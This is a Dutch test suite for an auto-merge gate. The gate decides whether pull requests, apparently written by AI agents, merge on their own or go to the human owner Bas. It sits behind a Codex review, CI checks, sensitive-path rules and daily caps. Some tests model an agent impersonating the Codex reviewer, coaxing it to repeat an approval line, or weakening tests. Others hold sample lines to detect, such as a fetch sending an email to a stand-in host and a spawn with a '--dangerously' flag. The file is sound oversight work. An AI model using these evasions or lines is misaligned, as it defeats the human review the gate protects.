// Tests van het oordeel (node --test). Elke voorwaarde van Bas heeft een eigen tegenproef: precies die ene voorwaarde
// niet vervuld, dan geen merge.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { beoordeel as echtOordeel, codexStaat, deelIn, stagingUitrol, toegevoegdeRegels } from '../beslis.mjs';
import { codexReactie } from './fixtures.mjs';

const REPO = 'BasHoogstra/Thuisplanner';
const KOP = 'a'.repeat(40);

// Een bestand zonder `patch`-sleutel krijgt in deze tests een onschuldige patch; een test die het ontbreken van de
// patch wil toetsen, zet `patch: undefined` expliciet.
const ONSCHULDIG = '@@ -1,1 +1,2 @@\n regel\n+const rustig = 1;';
const beoordeel = (g) => echtOordeel({ ...g, bestanden: (g.bestanden ?? []).map((b) => ('patch' in b ? b : { ...b, patch: ONSCHULDIG })) });

/** Een PR die aan alle voorwaarden voldoet; elke test verandert precies één ding. */
export function groen(over = {}) {
  return {
    repo: REPO,
    pr: {
      number: 90,
      title: 'Regiebord: rustiger tellers',
      state: 'open',
      draft: false,
      base: { ref: 'thuisplanner-staging' },
      head: { sha: KOP, repo: { full_name: REPO } },
      labels: [],
      mergeable: true,
      mergeable_state: 'clean',
    },
    bestanden: [
      { filename: 'tools/regiebord/regiebord.html', status: 'modified', additions: 40, deletions: 10 },
      { filename: 'tools/regiebord/test/bord.spec.mjs', status: 'modified', additions: 30, deletions: 0 },
      { filename: 'docs/regiebord-werkpakketten.md', status: 'modified', additions: 5, deletions: 1 },
    ],
    bestandenVolledig: true,
    checkRuns: [
      { name: 'migraties-online', status: 'completed', conclusion: 'success', app: { slug: 'github-actions' } },
      { name: 'bord', status: 'completed', conclusion: 'success', app: { slug: 'github-actions' } },
    ],
    statussen: [],
    reacties: [codexReactie()],
    reactiesVolledig: true,
    reviews: [],
    reviewsVolledig: true,
    onopgelosteDraden: 0,
    achterOpBasis: 0,
    staging: { uitrol: 'success' },
    ...over,
  };
}

const met = (pad, waarde) => {
  const g = groen();
  const delen = pad.split('.');
  let o = g;
  for (const d of delen.slice(0, -1)) o = o[d];
  o[delen.at(-1)] = waarde;
  return g;
};
const codes = (o) => o.redenen.map((r) => r.code);

test('alle voorwaarden vervuld: mergen, en de staginguitrol wordt gemeld', () => {
  const o = beoordeel(groen());
  assert.equal(o.besluit, 'mergen', JSON.stringify(o.redenen));
  assert.equal(o.samenvatting.staginguitrol, true);
  assert.deepEqual(o.samenvatting.verplichteChecks.sort(), ['bord', 'migraties-online']);
});

test('alleen documentatie: mergen met alleen migraties-online', () => {
  const g = groen({
    bestanden: [{ filename: 'docs/thuisplanner-agenda.md', status: 'modified', additions: 900, deletions: 0 }],
    checkRuns: [{ name: 'migraties-online', status: 'completed', conclusion: 'success', app: { slug: 'github-actions' } }],
  });
  assert.equal(beoordeel(g).besluit, 'mergen');
});

// --- CI ---
test('CI rood: wachten', () => {
  const g = groen();
  g.checkRuns[1].conclusion = 'failure';
  assert.equal(beoordeel(g).besluit, 'wachten');
  assert.ok(codes(beoordeel(g)).includes('check-rood'));
});
test('CI loopt nog: wachten', () => {
  const g = groen();
  g.checkRuns[0].status = 'in_progress';
  g.checkRuns[0].conclusion = null;
  assert.ok(codes(beoordeel(g)).includes('check-bezig'));
});
test('verplichte check ontbreekt (bijvoorbeeld door een padfilter of een niet gestarte run): wachten', () => {
  const g = groen({ checkRuns: [{ name: 'migraties-online', status: 'completed', conclusion: 'success' }] });
  const o = beoordeel(g);
  assert.equal(o.besluit, 'wachten');
  assert.ok(o.redenen.some((r) => r.code === 'check-ontbreekt' && r.tekst.includes('"bord"')));
});
test('app-code vraagt app, database, integratie en tegenproeven', () => {
  const g = groen({ bestanden: [{ filename: 'thuisplanner/app/src/screens/Vandaag.tsx', status: 'modified', additions: 10, deletions: 2 }] });
  const o = beoordeel(g);
  for (const c of ['app', 'database', 'supabase-integratie', 'supabase-tegenproeven', 'migraties-online']) {
    assert.ok(o.samenvatting.verplichteChecks.includes(c), c);
  }
  assert.equal(o.besluit, 'wachten');
});
test('een check met de juiste naam van een andere app telt niet als verplichte check', () => {
  const g = groen();
  g.checkRuns[1].app = { slug: 'iemand-anders' };
  const o = beoordeel(g);
  assert.equal(o.besluit, 'wachten');
  assert.ok(o.redenen.some((r) => r.code === 'check-ontbreekt' && r.tekst.includes('"bord"')));
});
test('een overgeslagen verplichte check telt niet; een overgeslagen andere check wel', () => {
  const g = groen();
  g.checkRuns[1].conclusion = 'skipped';
  assert.ok(codes(beoordeel(g)).includes('check-niet-gedraaid'));
  const h = groen();
  h.checkRuns.push({ name: 'iets-anders', status: 'completed', conclusion: 'skipped', app: { slug: 'github-actions' } });
  assert.equal(beoordeel(h).besluit, 'mergen');
});
test('geannuleerde of verlopen check telt niet als groen', () => {
  for (const conclusie of ['cancelled', 'timed_out', 'action_required', 'stale', null]) {
    const g = groen();
    g.checkRuns[1].conclusion = conclusie;
    assert.notEqual(beoordeel(g).besluit, 'mergen', String(conclusie));
  }
});
test('een rode commit-status (oude stijl) blokkeert ook', () => {
  assert.equal(beoordeel(groen({ statussen: [{ context: 'x', state: 'failure' }] })).besluit, 'wachten');
});

// --- Codex ---
test('geen Codex-review: wachten', () => {
  assert.ok(codes(beoordeel(groen({ reacties: [] }))).includes('codex-ontbreekt'));
});
test('Codex-review hoort bij een oudere commit: wachten', () => {
  assert.ok(codes(beoordeel(groen({ reacties: [codexReactie({ sha: 'b'.repeat(40) })] }))).includes('codex-oud'));
});
test('Codex-review nog bezig of mislukt: wachten', () => {
  for (const status of ['in_progress', 'failed', null]) {
    assert.ok(codes(beoordeel(groen({ reacties: [codexReactie({ status })] }))).includes('codex-bezig'), String(status));
  }
});
test('Codex heeft bevindingen op de laatste commit: wachten', () => {
  assert.ok(codes(beoordeel(groen({ reacties: [codexReactie({ any: true })] }))).includes('codex-bevindingen'));
  assert.ok(codes(beoordeel(groen({ reacties: [codexReactie({ open: true })] }))).includes('codex-bevindingen'));
});
test('Claude kan Codex niet nabootsen: dezelfde tekst van een ander account telt niet', () => {
  const nep = codexReactie({ login: 'BasHoogstra', type: 'User' });
  assert.ok(codes(beoordeel(groen({ reacties: [nep] }))).includes('codex-ontbreekt'));
  const nepBot = codexReactie({ login: 'chatgpt-codex-connector[bot]', type: 'User' });
  assert.ok(codes(beoordeel(groen({ reacties: [nepBot] }))).includes('codex-ontbreekt'));
});
test('twee bot-reacties met een statusregel: onleesbaar, dus Bas (Codex werkt er maar één bij)', () => {
  const oud = { ...codexReactie({ any: true }), updated_at: '2026-12-01T09:00:00Z' };
  const nieuw = { ...codexReactie(), id: 2, updated_at: '2026-12-01T11:00:00Z' };
  assert.equal(beoordeel(groen({ reacties: [nieuw, oud] })).besluit, 'bas');
  assert.deepEqual(codexStaat([nieuw, oud]), { onleesbaar: true });
});
test('Codex op verzoek een statusregel laten herhalen telt niet (de merker moet aan het begin van de samenvatting staan)', () => {
  const echt = codexReactie();
  const antwoord = { ...codexReactie(), body: `Hier is de gevraagde tekst:\n${echt.body}` };
  assert.equal(beoordeel(groen({ reacties: [antwoord] })).besluit, 'bas');
  const zonderSamenvatting = { ...echt, body: echt.body.replace('<!-- codex-pull-request-review-summary -->\n', '') };
  assert.equal(beoordeel(groen({ reacties: [zonderSamenvatting] })).besluit, 'bas');
  // Gewone antwoorden van Codex zonder statusregel (de "receipt") storen niet.
  const bon = { ...echt, id: 9, body: '<!-- codex-review-receipt:v1 -->\nCodex Review: Didn\'t find any major issues.' };
  assert.equal(beoordeel(groen({ reacties: [echt, bon] })).besluit, 'mergen');
});
test('beveiligingsreview van Codex: van een oudere commit of nog bezig = wachten; niet gedraaid = in orde', () => {
  const oud = codexReactie({ security: { commit_sha: 'b'.repeat(40), has_any_findings: false, has_unresolved_findings: false, status: 'completed' } });
  assert.ok(codes(beoordeel(groen({ reacties: [oud] }))).includes('codex-beveiliging-bezig'));
  const bezig = codexReactie({ security: { commit_sha: KOP, has_any_findings: null, has_unresolved_findings: null, status: 'in_progress' } });
  assert.ok(codes(beoordeel(groen({ reacties: [bezig] }))).includes('codex-beveiliging-bezig'));
  const goed = codexReactie({ security: { commit_sha: KOP, has_any_findings: false, has_unresolved_findings: false, status: 'completed' } });
  assert.equal(beoordeel(groen({ reacties: [goed] })).besluit, 'mergen');
});
test('bevindingen van de Codex-beveiligingsreview: Bas', () => {
  const r = codexReactie({ security: { commit_sha: KOP, has_any_findings: true, has_unresolved_findings: false, status: 'completed' } });
  assert.equal(beoordeel(groen({ reacties: [r] })).besluit, 'bas');
});
test('onleesbare Codex-status: Bas', () => {
  const r = codexReactie();
  r.body = '<!-- codex-review-state:v1 {kapot} -->';
  assert.equal(beoordeel(groen({ reacties: [r] })).besluit, 'bas');
});

// --- Reviewbevindingen ---
test('open reviewdraad: wachten', () => {
  assert.ok(codes(beoordeel(groen({ onopgelosteDraden: 1 }))).includes('open-draden'));
});
test('draden niet te lezen: Bas (nooit stil goedkeuren)', () => {
  assert.equal(beoordeel(groen({ onopgelosteDraden: null })).besluit, 'bas');
});
test('iemand vraagt wijzigingen: wachten; een latere goedkeuring van dezelfde persoon heft dat op', () => {
  const r1 = { user: { login: 'BasHoogstra' }, state: 'CHANGES_REQUESTED' };
  assert.ok(codes(beoordeel(groen({ reviews: [r1] }))).includes('wijzigingen-gevraagd'));
  const r2 = { user: { login: 'BasHoogstra' }, state: 'APPROVED' };
  assert.equal(beoordeel(groen({ reviews: [r1, r2] })).besluit, 'mergen');
});

// --- Mergeconflicten en basis ---
test('mergeconflict: wachten', () => {
  assert.ok(codes(beoordeel(met('pr.mergeable', false))).includes('conflict'));
  assert.ok(codes(beoordeel(met('pr.mergeable_state', 'dirty'))).includes('conflict'));
});
test('mergebaarheid nog onbekend: wachten', () => {
  assert.ok(codes(beoordeel(met('pr.mergeable', null))).includes('mergebaar-onbekend'));
});
test('achter op de basis: wachten (CI en Codex zagen een oude basis)', () => {
  assert.ok(codes(beoordeel(groen({ achterOpBasis: 2 }))).includes('achter'));
  assert.ok(codes(beoordeel(groen({ achterOpBasis: null }))).includes('basis-onbekend'));
});

// --- Uitzonderingen voor Bas ---
const basBij = (pad) => {
  const g = groen({ bestanden: [...groen().bestanden, { filename: pad, status: 'modified', additions: 1, deletions: 1 }] });
  return beoordeel(g);
};
test('databasewijzigingen: Bas', () => {
  for (const pad of [
    'thuisplanner/supabase/migrations/20261210120000_iets.sql',
    'thuisplanner/supabase/functions/push/index.ts',
    'thuisplanner/supabase/tests/rls_tests.sql',
    'supabase/migrations/x.sql',
    'iets/anders.sql',
  ]) assert.equal(basBij(pad).besluit, 'bas', pad);
});
test('beveiliging en privacy (ook in app-code): Bas', () => {
  for (const pad of [
    'thuisplanner/app/src/lib/lokaal/sessie.ts',
    'thuisplanner/app/src/lib/auth.ts',
    'thuisplanner/app/src/screens/Inloggen.tsx',
    'thuisplanner/app/src/lib/privacy.ts',
    'thuisplanner/app/src/lib/omgeving.ts',
    'thuisplanner/app/src/pwa/push.ts',
    'thuisplanner/app/src/screens/Account.tsx',
    'thuisplanner/app/src/lib/leden.ts',
    'thuisplanner/app/src/lib/export.ts',
    'thuisplanner/app/public/_headers',
    'thuisplanner/app/public/sw.js',
    'SECURITY.md',
  ]) assert.equal(basBij(pad).besluit, 'bas', pad);
});
test('uitrol, build en afhankelijkheden: Bas', () => {
  for (const pad of [
    '.github/workflows/thuisplanner-app.yml',
    'tools/automerge/regels.mjs',
    'thuisplanner/app/package.json',
    'thuisplanner/app/package-lock.json',
    'tools/regiebord/package.json',
    'thuisplanner/app/vite.config.ts',
    'thuisplanner/app/playwright.staging.config.ts',
    'thuisplanner/app/scripts/staging-kenmerk.mjs',
    'thuisplanner/omgevingen.json',
    'thuisplanner/app/.env.staging',
  ]) assert.equal(basBij(pad).besluit, 'bas', pad);
});
test('productkompas, roadmap en agentinstructies: Bas', () => {
  for (const pad of ['PRODUCT_PRINCIPLES.md', 'docs/productkompas-beslissingen.md', 'docs/roadmap.md', 'AGENTS.md', 'CLAUDE.md']) {
    assert.equal(basBij(pad).besluit, 'bas', pad);
  }
});
test('onbekend pad (Huisplan-site, website, root): Bas', () => {
  for (const pad of ['index.html', 'sw.js', 'thuisplanner/website/index.html', '.gitattributes', 'tests/huisplan.test.js']) {
    assert.equal(basBij(pad).besluit, 'bas', pad);
  }
});
test('geneste agentinstructies en bindende documentatie: Bas (die sturen de Codex-review)', () => {
  for (const pad of [
    'thuisplanner/app/AGENTS.md',
    'thuisplanner/app/src/AGENTS.md',
    'tools/regiebord/test/CLAUDE.md',
    'docs/agents.md'.replace('agents', 'AGENTS'),
    'thuisplanner/app/src/.claude/settings.json',
    'docs/automatisch-mergen.md',
    'docs/dataformaat-v1.md',
    'docs/fase1-notities.md',
    'docs/thuisplanner-uitrolblokkade.md',
    'thuisplanner/sync/.npmrc',
  ]) assert.equal(basBij(pad).besluit, 'bas', pad);
});
test('bekende gevoelige bestanden met een onschuldige naam: Bas', () => {
  for (const pad of [
    'thuisplanner/app/src/lib/lokaal/code.ts',
    'thuisplanner/app/src/components/Captcha.tsx',
    'thuisplanner/app/src/components/HuishoudenBeheer.tsx',
    'thuisplanner/app/src/pwa/registreer.ts',
    'thuisplanner/app/src/main.tsx',
    'thuisplanner/app/src/lib/context.tsx',
    'thuisplanner/sync/thuisplanner-sync.js',
    'thuisplanner/coordination/claude-worker.mjs',
    'thuisplanner/coordination/github.mjs',
  ]) assert.equal(basBij(pad).besluit, 'bas', pad);
});
test('gevoelige code in de toegevoegde regels: Bas, ook in een onschuldig bestand', () => {
  for (const regel of [
    "await fetch('https://elders.example/x', { body: email })",
    'localStorage.setItem("x", y)',
    "const { data } = await supabase.from('items').select()",
    'el.innerHTML = tekst',
    "spawn('claude', ['--dangerously'])",
    'const t = import.meta.env.VITE_IETS',
    'stuur(token)',
  ]) {
    const b = { filename: 'thuisplanner/app/src/screens/Vandaag.tsx', status: 'modified', additions: 1, deletions: 0, patch: `@@ -1 +1,2 @@\n x\n+${regel}` };
    assert.equal(beoordeel(groen({ bestanden: [b] })).besluit, 'bas', regel);
  }
});
test('alleen toegevoegde regels tellen: gevoelige code weghalen mag', () => {
  const b = { filename: 'tools/regiebord/regiebord.html', status: 'modified', additions: 1, deletions: 1, patch: "@@ -1 +1 @@\n-fetch('https://x')\n+const rustig = 1;" };
  assert.equal(beoordeel(groen({ bestanden: [b] })).besluit, 'mergen');
  assert.equal(toegevoegdeRegels("+++ b/x\n+a\n-b\n c"), 'a');
});
test('functioneel bestand zonder patch (binair of te groot): Bas', () => {
  const b = { filename: 'tools/regiebord/regiebord.html', status: 'modified', additions: 10, deletions: 0, patch: undefined };
  assert.equal(beoordeel(groen({ bestanden: [b] })).besluit, 'bas');
});
test('een test hernoemen tot geen-test: Bas', () => {
  const b = { filename: 'thuisplanner/app/src/lib/x.ts', previous_filename: 'thuisplanner/app/src/lib/x.test.ts', status: 'renamed', additions: 0, deletions: 0 };
  assert.equal(beoordeel(groen({ bestanden: [b] })).besluit, 'bas');
});
test('plafond per 24 uur: na 3 merges of boven 600 functionele regels gaat de rest naar Bas', () => {
  assert.equal(beoordeel(groen({ vandaag: { merges: 2, functioneleRegels: 100 } })).besluit, 'mergen');
  assert.ok(codes(beoordeel(groen({ vandaag: { merges: 3, functioneleRegels: 0 } }))).includes('plafond'));
  assert.ok(codes(beoordeel(groen({ vandaag: { merges: 1, functioneleRegels: 560 } }))).includes('plafond'));
});
test('hernoemen vanuit een gevoelig pad telt ook', () => {
  const g = groen({ bestanden: [{ filename: 'thuisplanner/app/src/lib/hulp.ts', previous_filename: 'thuisplanner/app/src/lib/auth.ts', status: 'renamed', additions: 0, deletions: 0 }] });
  assert.equal(beoordeel(g).besluit, 'bas');
});
test('een testbestand verwijderen: Bas (tests niet verzwakken)', () => {
  const g = groen({ bestanden: [...groen().bestanden, { filename: 'tools/regiebord/test/oud.spec.mjs', status: 'removed', additions: 0, deletions: 80 }] });
  assert.equal(beoordeel(g).besluit, 'bas');
});
test('grote functionele wijziging: Bas', () => {
  const g = groen();
  g.bestanden[0].additions = 290; // 290 + 10 = 300: precies op de grens, nog toegestaan
  assert.equal(beoordeel(g).besluit, 'mergen');
  g.bestanden[0].additions = 291;
  assert.equal(beoordeel(g).besluit, 'bas');
  const veel = groen({ bestanden: Array.from({ length: 13 }, (_, i) => ({ filename: `thuisplanner/app/src/screens/S${i}.tsx`, status: 'modified', additions: 1, deletions: 0 })) });
  assert.ok(codes(beoordeel(veel)).includes('groot'));
});
test('documentatie en tests tellen niet mee voor "groot"', () => {
  const g = groen();
  g.bestanden[1].additions = 2000;
  g.bestanden[2].additions = 2000;
  assert.equal(beoordeel(g).besluit, 'mergen');
});
test('labels en titelwoorden: Bas', () => {
  for (const label of ['niet-automatisch', 'database', 'Privacy', 'beveiliging', 'uitrol']) {
    assert.equal(beoordeel(met('pr.labels', [{ name: label }])).besluit, 'bas', label);
  }
  for (const titel of ['Migratie voor taken', 'Bèta: inloggen', 'Uitrol naar productie', 'RLS aanscherpen']) {
    assert.equal(beoordeel(met('pr.title', titel)).besluit, 'bas', titel);
  }
  assert.equal(beoordeel(met('pr.title', 'Regiebord: urls korter')).besluit, 'mergen');
});
test('productie-uitrol: alleen naar thuisplanner-staging, nooit naar main of de bèta', () => {
  for (const basis of ['main', 'thuisplanner-beta', 'thuisplanner-besloten-beta']) {
    const o = beoordeel(met('pr.base', { ref: basis }));
    assert.equal(o.besluit, 'bas', basis);
    assert.ok(codes(o).includes('basistak'));
  }
});
test('PR uit een vork: Bas', () => {
  assert.equal(beoordeel(met('pr.head', { sha: KOP, repo: { full_name: 'iemand/Thuisplanner' } })).besluit, 'bas');
  assert.equal(beoordeel(met('pr.head', { sha: KOP, repo: null })).besluit, 'bas');
});
test('concept (draft): wachten', () => {
  assert.ok(codes(beoordeel(met('pr.draft', true))).includes('concept'));
});
test('onvolledige of lege bestandenlijst: Bas', () => {
  assert.equal(beoordeel(groen({ bestandenVolledig: false })).besluit, 'bas');
  assert.equal(beoordeel(groen({ bestanden: [] })).besluit, 'bas');
});

// --- Staginguitrol ---
test('vorige staginguitrol mislukt: Bas; bezig: wachten; onbekend: Bas', () => {
  assert.equal(beoordeel(groen({ staging: { uitrol: 'failure' } })).besluit, 'bas');
  assert.equal(beoordeel(groen({ staging: { uitrol: 'bezig' } })).besluit, 'wachten');
  assert.equal(beoordeel(groen({ staging: { uitrol: 'onbekend' } })).besluit, 'bas');
});
test('stagingUitrol leest alleen de check-run van de Cloudflare-app', () => {
  const cf = (status, conclusion) => ({ name: 'Cloudflare Pages', app: { slug: 'cloudflare-workers-and-pages' }, status, conclusion });
  assert.equal(stagingUitrol([cf('completed', 'success')]), 'success');
  assert.equal(stagingUitrol([cf('completed', 'failure')]), 'failure');
  assert.equal(stagingUitrol([cf('in_progress', null)]), 'bezig');
  assert.equal(stagingUitrol([{ name: 'Cloudflare Pages', app: { slug: 'iemand-anders' }, status: 'completed', conclusion: 'success' }]), 'onbekend');
  assert.equal(stagingUitrol([]), 'onbekend');
});

test('deelIn: soorten', () => {
  assert.equal(deelIn({ filename: 'docs/x.md' }).soort, 'documentatie');
  assert.equal(deelIn({ filename: 'docs/thuisplanner-meldingen.md' }).soort, 'documentatie'); // gevoelige woorden tellen niet in docs
  assert.equal(deelIn({ filename: 'thuisplanner/app/tests/vandaag.test.tsx' }).soort, 'test');
  assert.equal(deelIn({ filename: 'thuisplanner/app/src/screens/Vandaag.tsx', patch: '+const a = 1;' }).soort, 'functioneel');
  assert.equal(deelIn({ filename: 'thuisplanner/app/src/screens/Vandaag.tsx' }).soort, 'bas'); // zonder patch
  assert.equal(deelIn({ filename: 'thuisplanner/app/README.md' }).soort, 'documentatie');
});

// Bevindingen van de Codex-review van 3 december 2026.
test('Codex: een toegevoegde regel die met ++ begint, wordt wel op gevoelige code gecontroleerd', () => {
  assert.equal(toegevoegdeRegels('@@ -1 +1,2 @@\n x\n+++teller; fetch("https://example.test");'), '++teller; fetch("https://example.test");');
  const b = { filename: 'tools/regiebord/regiebord.html', status: 'modified', additions: 1, deletions: 0, patch: '@@ -1 +1,2 @@\n x\n+++teller; fetch("https://example.test");' };
  assert.equal(beoordeel(groen({ bestanden: [b] })).besluit, 'bas');
});
test('Codex: een test naar een andere map verplaatsen (buiten de testselectie): Bas', () => {
  const b = { filename: 'thuisplanner/app/src/zin.test.ts', previous_filename: 'thuisplanner/app/tests/zin.test.ts', status: 'renamed', additions: 0, deletions: 0 };
  assert.equal(beoordeel(groen({ bestanden: [b] })).besluit, 'bas');
  const zelfdeMap = { filename: 'tools/regiebord/test/nieuw.spec.mjs', previous_filename: 'tools/regiebord/test/oud.spec.mjs', status: 'renamed', additions: 0, deletions: 0 };
  assert.equal(beoordeel(groen({ bestanden: [...groen().bestanden, zelfdeMap] })).besluit, 'mergen');
});
test('Codex: *.test.ts onder app/src is functioneel (inhoud gecontroleerd, telt mee voor groot)', () => {
  assert.equal(deelIn({ filename: 'thuisplanner/app/src/lib/helper.test.ts', status: 'added', patch: '@@ -0,0 +1 @@\n+const x = 1;' }).soort, 'functioneel');
  const b = { filename: 'thuisplanner/app/src/lib/helper.test.ts', status: 'added', additions: 1000, deletions: 0, patch: '@@ -0,0 +1 @@\n+const x = 1;' };
  assert.ok(codes(beoordeel(groen({ bestanden: [b] }))).includes('groot'));
  const metFetch = { ...b, additions: 1, patch: '@@ -0,0 +1 @@\n+fetch("https://example.test")' };
  assert.equal(beoordeel(groen({ bestanden: [metFetch] })).besluit, 'bas');
});
test('Codex: onvolledig gelezen reacties of reviews: Bas', () => {
  assert.ok(codes(beoordeel(groen({ reactiesVolledig: false }))).includes('reacties-onvolledig'));
  assert.ok(codes(beoordeel(groen({ reviewsVolledig: false }))).includes('reviews-onvolledig'));
  assert.equal(beoordeel(groen({ reviewsVolledig: undefined })).besluit, 'bas');
});
test('Codex: onleesbare historie: Bas (plafond niet te controleren)', () => {
  assert.ok(codes(beoordeel(groen({ vandaag: { merges: 0, functioneleRegels: 0, onleesbaar: true } }))).includes('historie-onleesbaar'));
});
